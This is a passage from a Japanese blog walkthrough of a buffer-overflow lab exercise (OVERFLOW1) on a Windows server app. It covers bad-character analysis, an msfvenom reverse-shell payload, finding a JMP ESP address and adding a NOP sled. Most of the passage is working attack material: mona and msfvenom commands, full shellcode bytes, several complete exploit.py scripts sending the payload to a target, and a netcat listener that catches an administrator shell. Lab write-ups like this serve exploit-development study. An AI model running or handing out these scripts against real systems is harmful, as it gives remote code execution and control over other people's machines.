badchar = "\x01\x02\x03\x04\x05\x06\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2f\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff"

string = "OVERFLOW1 " + 1978*"A" + 4*"B" + badchar

with socket.socket() as s:
    s.connect((ip, port))
    print("sending pattern")
    s.send(bytes(string, 'latin-1'))
```

先程の悪い文字は入ってないですね。

次に、Monaで作成した一覧からも以下のコマンドで悪い文字を除外して一覧を作り直します。

```
!mona bytearray -b "\x00\x07\x2e\xa0"
```

そうすると、作業ディレクトに新しく一覧のファイルが作成されています。

![](./images/2023_05_3aecb9d1.png)

さてこれで準備はOKなので、先程修正したコードを実行します。

```
$ python3 badchars.py
```

Immunity Debuggerで確認をします。先ほどと同じ様に、ESPの中身を「Fllow in Dump」で確認します。

![](./images/2023_05_f2bbff34.png)

07とかは無いようです。また、以下のコマンドで先程更新した一覧と、メモリ上のバイトを比較します。

```
!mona compare -f C:\mona\oscp\bytearray.bin -a esp
```

Unmodifiedとなり、変換されてしまったおかしな文字列がないと言うことが確認できます。

![](./images/2023_05_6d32db43.png)

今回試しに、「08」「2f」は除外しませんでしたが、やはり１つ前の文字が悪さをしていました。

よって、ここでの悪い文字の調査は以下と判明しました。

\x00\x07\x2e\xa0

### 5. 使用する事が出来ないバイナリを使用しないで、シェルコードを作成

次に悪い文字を使用せずにシェルコードを作成します。以下のコマンドを実行します。

```
msfvenom -p windows/shell_reverse_tcp LHOST=10.6.65.109 LPORT=4444 EXITFUNC=thread -b "\x00\x07\x2e\xa0" -f python -v "shellcode"
```

LHOSTは自分のIPアドレス、LPORTは待ち受けるポートです。また、「-b」で悪い文字を除外します。

実行するとシェルコードが作成されます。

```
shellcode =  b""                                                                                                                              
shellcode += b"\xba\xa6\xbf\x50\xfa\xd9\xe1\xd9\x74\x24\xf4"                                                                                  
shellcode += b"\x5f\x33\xc9\xb1\x52\x31\x57\x12\x83\xc7\x04"                                                                                  
shellcode += b"\x03\xf1\xb1\xb2\x0f\x01\x25\xb0\xf0\xf9\xb6"                                                                                  
shellcode += b"\xd5\x79\x1c\x87\xd5\x1e\x55\xb8\xe5\x55\x3b"                                                                                  
shellcode += b"\x35\x8d\x38\xaf\xce\xe3\x94\xc0\x67\x49\xc3"                                                                                  
shellcode += b"\xef\x78\xe2\x37\x6e\xfb\xf9\x6b\x50\xc2\x31"                                                                                  
shellcode += b"\x7e\x91\x03\x2f\x73\xc3\xdc\x3b\x26\xf3\x69"                                                                                  
shellcode += b"\x71\xfb\x78\x21\x97\x7b\x9d\xf2\x96\xaa\x30"                                                                                  
shellcode += b"\x88\xc0\x6c\xb3\x5d\x79\x25\xab\x82\x44\xff"                                                                                  
shellcode += b"\x40\x70\x32\xfe\x80\x48\xbb\xad\xed\x64\x4e"                                                                                  
shellcode += b"\xaf\x2a\x42\xb1\xda\x42\xb0\x4c\xdd\x91\xca"                                                                                  
shellcode += b"\x8a\x68\x01\x6c\x58\xca\xed\x8c\x8d\x8d\x66"                                                                                  
shellcode += b"\x82\x7a\xd9\x20\x87\x7d\x0e\x5b\xb3\xf6\xb1"                                                                                  
shellcode += b"\x8b\x35\x4c\x96\x0f\x1d\x16\xb7\x16\xfb\xf9"                                                                                  
shellcode += b"\xc8\x48\xa4\xa6\x6c\x03\x49\xb2\x1c\x4e\x06"                                                                                  
shellcode += b"\x77\x2d\x70\xd6\x1f\x26\x03\xe4\x80\x9c\x8b"                                                                                  
shellcode += b"\x44\x48\x3b\x4c\xaa\x63\xfb\xc2\x55\x8c\xfc"                                                                                  
shellcode += b"\xcb\x91\xd8\xac\x63\x33\x61\x27\x73\xbc\xb4"                                                                                  
shellcode += b"\xe8\x23\x12\x67\x49\x93\xd2\xd7\x21\xf9\xdc"                                                                                  
shellcode += b"\x08\x51\x02\x37\x21\xf8\xf9\xd0\x44\xfb\x40"                                                                                  
shellcode += b"\x4c\x31\x01\x42\x9f\x9d\x8c\xa4\xf5\x0d\xd9"                                                                                  
shellcode += b"\x7f\x62\xb7\x40\x0b\x13\x38\x5f\x76\x13\xb2"                                                                                  
shellcode += b"\x6c\x87\xda\x33\x18\x9b\x8b\xb3\x57\xc1\x1a"                                                                                  
shellcode += b"\xcb\x4d\x6d\xc0\x5e\x0a\x6d\x8f\x42\x85\x3a"                                                                                  
shellcode += b"\xd8\xb5\xdc\xae\xf4\xec\x76\xcc\x04\x68\xb0"                                                                                  
shellcode += b"\x54\xd3\x49\x3f\x55\x96\xf6\x1b\x45\x6e\xf6"                                                                                  
shellcode += b"\x27\x31\x3e\xa1\xf1\xef\xf8\x1b\xb0\x59\x53"                                                                                  
shellcode += b"\xf7\x1a\x0d\x22\x3b\x9d\x4b\x2b\x16\x6b\xb3"                                                                                  
shellcode += b"\x9a\xcf\x2a\xcc\x13\x98\xba\xb5\x49\x38\x44"                                                                                  
shellcode += b"\x6c\xca\x58\xa7\xa4\x27\xf1\x7e\x2d\x8a\x9c"                                                                                  
shellcode += b"\x80\x98\xc9\x98\x02\x28\xb2\x5e\x1a\x59\xb7"                                                                                  
shellcode += b"\x1b\x9c\xb2\xc5\x34\x49\xb4\x7a\x34\x58"
```

生成されたシェルコードを使って、「exploit.py」を作成しました。

```
#!/usr/bin/env python3

import socket

ip = "10.10.161.150"
port = 1337

shellcode =  ""
shellcode += "\xba\xd2\xe8\x90\x97\xdb\xdb\xd9\x74\x24\xf4"
shellcode += "\x5e\x29\xc9\xb1\x52\x31\x56\x12\x83\xc6\x04"
shellcode += "\x03\x84\xe6\x72\x62\xd4\x1f\xf0\x8d\x24\xe0"
shellcode += "\x95\x04\xc1\xd1\x95\x73\x82\x42\x26\xf7\xc6"
shellcode += "\x6e\xcd\x55\xf2\xe5\xa3\x71\xf5\x4e\x09\xa4"
shellcode += "\x38\x4e\x22\x94\x5b\xcc\x39\xc9\xbb\xed\xf1"
shellcode += "\x1c\xba\x2a\xef\xed\xee\xe3\x7b\x43\x1e\x87"
shellcode += "\x36\x58\x95\xdb\xd7\xd8\x4a\xab\xd6\xc9\xdd"
shellcode += "\xa7\x80\xc9\xdc\x64\xb9\x43\xc6\x69\x84\x1a"
shellcode += "\x7d\x59\x72\x9d\x57\x93\x7b\x32\x96\x1b\x8e"
shellcode += "\x4a\xdf\x9c\x71\x39\x29\xdf\x0c\x3a\xee\x9d"
shellcode += "\xca\xcf\xf4\x06\x98\x68\xd0\xb7\x4d\xee\x93"
shellcode += "\xb4\x3a\x64\xfb\xd8\xbd\xa9\x70\xe4\x36\x4c"
shellcode += "\x56\x6c\x0c\x6b\x72\x34\xd6\x12\x23\x90\xb9"
shellcode += "\x2b\x33\x7b\x65\x8e\x38\x96\x72\xa3\x63\xff"
shellcode += "\xb7\x8e\x9b\xff\xdf\x99\xe8\xcd\x40\x32\x66"
shellcode += "\x7e\x08\x9c\x71\x81\x23\x58\xed\x7c\xcc\x99"
shellcode += "\x24\xbb\x98\xc9\x5e\x6a\xa1\x81\x9e\x93\x74"
shellcode += "\x05\xce\x3b\x27\xe6\xbe\xfb\x97\x8e\xd4\xf3"
shellcode += "\xc8\xaf\xd7\xd9\x60\x45\x22\x8a\x84\x9c\x6d"
shellcode += "\x27\xf1\xa2\x6d\xa6\x5d\x2a\x8b\xa2\x4d\x7a"
shellcode += "\x04\x5b\xf7\x27\xde\xfa\xf8\xfd\x9b\x3d\x72"
shellcode += "\xf2\x5c\xf3\x73\x7f\x4e\x64\x74\xca\x2c\x23"
shellcode += "\x8b\xe0\x58\xaf\x1e\x6f\x98\xa6\x02\x38\xcf"
shellcode += "\xef\xf5\x31\x85\x1d\xaf\xeb\xbb\xdf\x29\xd3"
shellcode += "\x7f\x04\x8a\xda\x7e\xc9\xb6\xf8\x90\x17\x36"
shellcode += "\x45\xc4\xc7\x61\x13\xb2\xa1\xdb\xd5\x6c\x78"
shellcode += "\xb7\xbf\xf8\xfd\xfb\x7f\x7e\x02\xd6\x09\x9e"
shellcode += "\xb3\x8f\x4f\xa1\x7c\x58\x58\xda\x60\xf8\xa7"
shellcode += "\x31\x21\x18\x4a\x93\x5c\xb1\xd3\x76\xdd\xdc"
shellcode += "\xe3\xad\x22\xd9\x67\x47\xdb\x1e\x77\x22\xde"
shellcode += "\x5b\x3f\xdf\x92\xf4\xaa\xdf\x01\xf4\xfe"

command = "OVERFLOW1 "
offset = 1978 * "A"
jmp = "BBBB"
nops = ""

string = command + offset + jmp + nops + shellcode

with socket.socket() as s:
    s.connect((ip, port))
    print("sending exploit")
    s.send(bytes(string, 'latin-1'))
```

実行します。

```
$ python3 exploit.py
```

Immunity Debuggerで確認します。前回と同様に、ESPの中身を「Follow in Dump」で確認します。

![](./images/2023_05_9f1d567e.png)

EIPには引き続き、「BBBB」が。そして、スタックのTOPから、先ほど作成したシェルコードが入っていることが確認できました。

このコードはまだ未完成です。まだセットされていない変数、「jmp」と「nops」を以降のタスクでセットします。

### 6. シェルコードを実行させるために、EIPにJMP ESPの命令のアドレスをセット

ここでは、EIPにセットするシェルコードを実行するための命令文をメモリ上から探しそのアドレスを調査して、「jmp」の変数にセットします。

以下のコマンドを実行して、悪い文字が使われていないメモリ上での「JMP ESP」命令が実行されているアドレスを検索します。

```
!mona jmp -r esp -cpb "\x00\x07\x2e\xa0"
```

たくさん見つかりました。

![](./images/2023_05_85a4d024.png)

どれでもいいのですが、1番上の「625011AF」を試してみます。

「exploit.py」のjmp変数にこの値をセットしますが、リトルエイディアンを考慮して以下の様にコードを修正します。

```
#!/usr/bin/env python3

import socket

ip = "10.10.180.248"
port = 1337

shellcode =  ""
shellcode += "\xba\xd2\xe8\x90\x97\xdb\xdb\xd9\x74\x24\xf4"
shellcode += "\x5e\x29\xc9\xb1\x52\x31\x56\x12\x83\xc6\x04"
shellcode += "\x03\x84\xe6\x72\x62\xd4\x1f\xf0\x8d\x24\xe0"
shellcode += "\x95\x04\xc1\xd1\x95\x73\x82\x42\x26\xf7\xc6"
shellcode += "\x6e\xcd\x55\xf2\xe5\xa3\x71\xf5\x4e\x09\xa4"
shellcode += "\x38\x4e\x22\x94\x5b\xcc\x39\xc9\xbb\xed\xf1"
shellcode += "\x1c\xba\x2a\xef\xed\xee\xe3\x7b\x43\x1e\x87"
shellcode += "\x36\x58\x95\xdb\xd7\xd8\x4a\xab\xd6\xc9\xdd"
shellcode += "\xa7\x80\xc9\xdc\x64\xb9\x43\xc6\x69\x84\x1a"
shellcode += "\x7d\x59\x72\x9d\x57\x93\x7b\x32\x96\x1b\x8e"
shellcode += "\x4a\xdf\x9c\x71\x39\x29\xdf\x0c\x3a\xee\x9d"
shellcode += "\xca\xcf\xf4\x06\x98\x68\xd0\xb7\x4d\xee\x93"
shellcode += "\xb4\x3a\x64\xfb\xd8\xbd\xa9\x70\xe4\x36\x4c"
shellcode += "\x56\x6c\x0c\x6b\x72\x34\xd6\x12\x23\x90\xb9"
shellcode += "\x2b\x33\x7b\x65\x8e\x38\x96\x72\xa3\x63\xff"
shellcode += "\xb7\x8e\x9b\xff\xdf\x99\xe8\xcd\x40\x32\x66"
shellcode += "\x7e\x08\x9c\x71\x81\x23\x58\xed\x7c\xcc\x99"
shellcode += "\x24\xbb\x98\xc9\x5e\x6a\xa1\x81\x9e\x93\x74"
shellcode += "\x05\xce\x3b\x27\xe6\xbe\xfb\x97\x8e\xd4\xf3"
shellcode += "\xc8\xaf\xd7\xd9\x60\x45\x22\x8a\x84\x9c\x6d"
shellcode += "\x27\xf1\xa2\x6d\xa6\x5d\x2a\x8b\xa2\x4d\x7a"
shellcode += "\x04\x5b\xf7\x27\xde\xfa\xf8\xfd\x9b\x3d\x72"
shellcode += "\xf2\x5c\xf3\x73\x7f\x4e\x64\x74\xca\x2c\x23"
shellcode += "\x8b\xe0\x58\xaf\x1e\x6f\x98\xa6\x02\x38\xcf"
shellcode += "\xef\xf5\x31\x85\x1d\xaf\xeb\xbb\xdf\x29\xd3"
shellcode += "\x7f\x04\x8a\xda\x7e\xc9\xb6\xf8\x90\x17\x36"
shellcode += "\x45\xc4\xc7\x61\x13\xb2\xa1\xdb\xd5\x6c\x78"
shellcode += "\xb7\xbf\xf8\xfd\xfb\x7f\x7e\x02\xd6\x09\x9e"
shellcode += "\xb3\x8f\x4f\xa1\x7c\x58\x58\xda\x60\xf8\xa7"
shellcode += "\x31\x21\x18\x4a\x93\x5c\xb1\xd3\x76\xdd\xdc"
shellcode += "\xe3\xad\x22\xd9\x67\x47\xdb\x1e\x77\x22\xde"
shellcode += "\x5b\x3f\xdf\x92\xf4\xaa\xdf\x01\xf4\xfe"

command = "OVERFLOW1 "
offset = 1978 * "A"
jmp = "\xAF\x11\x50\x62" # 625011AF

string = command + offset + jmp + shellcode

with socket.socket() as s:
    s.connect((ip, port))
    print("sending exploit")
    s.send(bytes(string, 'latin-1'))
```

### 7. NOPSの設定

最後にシェルコード前にNOPをセットします。

NOPはアセンブリの「No Operation」の略です。何もせず次の命令に移ります。NOPを入れることにより、安全に確実に悪意あるコードが実行されるようにひと工夫します。

実際アセンブラコードは以下のような感じです。

![](./images/2023_05_bc34a5b6.png)

確実に「B」を指定して実行させたいところですが、しかしすこし手前の「A」に命令が移ってしまったとしても、そこがNOPであれば、NOPの終わりまでスライドして「B」を実行します。

「exploit.py」を以下のように修正します。

```
#!/usr/bin/env python3

import socket

ip = "10.10.180.248"
port = 1337

shellcode =  ""
shellcode += "\xba\xd2\xe8\x90\x97\xdb\xdb\xd9\x74\x24\xf4"
shellcode += "\x5e\x29\xc9\xb1\x52\x31\x56\x12\x83\xc6\x04"
shellcode += "\x03\x84\xe6\x72\x62\xd4\x1f\xf0\x8d\x24\xe0"
shellcode += "\x95\x04\xc1\xd1\x95\x73\x82\x42\x26\xf7\xc6"
shellcode += "\x6e\xcd\x55\xf2\xe5\xa3\x71\xf5\x4e\x09\xa4"
shellcode += "\x38\x4e\x22\x94\x5b\xcc\x39\xc9\xbb\xed\xf1"
shellcode += "\x1c\xba\x2a\xef\xed\xee\xe3\x7b\x43\x1e\x87"
shellcode += "\x36\x58\x95\xdb\xd7\xd8\x4a\xab\xd6\xc9\xdd"
shellcode += "\xa7\x80\xc9\xdc\x64\xb9\x43\xc6\x69\x84\x1a"
shellcode += "\x7d\x59\x72\x9d\x57\x93\x7b\x32\x96\x1b\x8e"
shellcode += "\x4a\xdf\x9c\x71\x39\x29\xdf\x0c\x3a\xee\x9d"
shellcode += "\xca\xcf\xf4\x06\x98\x68\xd0\xb7\x4d\xee\x93"
shellcode += "\xb4\x3a\x64\xfb\xd8\xbd\xa9\x70\xe4\x36\x4c"
shellcode += "\x56\x6c\x0c\x6b\x72\x34\xd6\x12\x23\x90\xb9"
shellcode += "\x2b\x33\x7b\x65\x8e\x38\x96\x72\xa3\x63\xff"
shellcode += "\xb7\x8e\x9b\xff\xdf\x99\xe8\xcd\x40\x32\x66"
shellcode += "\x7e\x08\x9c\x71\x81\x23\x58\xed\x7c\xcc\x99"
shellcode += "\x24\xbb\x98\xc9\x5e\x6a\xa1\x81\x9e\x93\x74"
shellcode += "\x05\xce\x3b\x27\xe6\xbe\xfb\x97\x8e\xd4\xf3"
shellcode += "\xc8\xaf\xd7\xd9\x60\x45\x22\x8a\x84\x9c\x6d"
shellcode += "\x27\xf1\xa2\x6d\xa6\x5d\x2a\x8b\xa2\x4d\x7a"
shellcode += "\x04\x5b\xf7\x27\xde\xfa\xf8\xfd\x9b\x3d\x72"
shellcode += "\xf2\x5c\xf3\x73\x7f\x4e\x64\x74\xca\x2c\x23"
shellcode += "\x8b\xe0\x58\xaf\x1e\x6f\x98\xa6\x02\x38\xcf"
shellcode += "\xef\xf5\x31\x85\x1d\xaf\xeb\xbb\xdf\x29\xd3"
shellcode += "\x7f\x04\x8a\xda\x7e\xc9\xb6\xf8\x90\x17\x36"
shellcode += "\x45\xc4\xc7\x61\x13\xb2\xa1\xdb\xd5\x6c\x78"
shellcode += "\xb7\xbf\xf8\xfd\xfb\x7f\x7e\x02\xd6\x09\x9e"
shellcode += "\xb3\x8f\x4f\xa1\x7c\x58\x58\xda\x60\xf8\xa7"
shellcode += "\x31\x21\x18\x4a\x93\x5c\xb1\xd3\x76\xdd\xdc"
shellcode += "\xe3\xad\x22\xd9\x67\x47\xdb\x1e\x77\x22\xde"
shellcode += "\x5b\x3f\xdf\x92\xf4\xaa\xdf\x01\xf4\xfe"

command = "OVERFLOW1 "
offset = 1978 * "A"
jmp = "\xAF\x11\x50\x62" # 625011AF
nops = 16 * "\x90"

string = command + offset + jmp + nops + shellcode

with socket.socket() as s:
    s.connect((ip, port))
    print("sending exploit")
    s.send(bytes(string, 'latin-1'))
```

コレで準備は整いました。

### 8. Administrator権限をKali上から奪取

「exploit.py」が上手く行けば、サーバーアプリのシェルを取れるはずです。

シェルコードで指定したリバースシェルをキャッチするためにkali上で、ncでポートをリッスンします。

```
$ nc -lvnp 4444
```

別のターミナルで、「exploit.py」を実行します。

```
$ python3 exploit.py
```

```
リバースシェルが成功すると、ncのリッスンにシェルが渡されて、リモート上のシェルを利用する事ができます。

この様に無事、管理者権限をダッシュすることができました。
```

![](./images/2023_05_ad77f21b.png)


## Tag
バッファ,オーバー,フロー,buffer,over,flow,Immunity,Debugger,mona,シェルコード
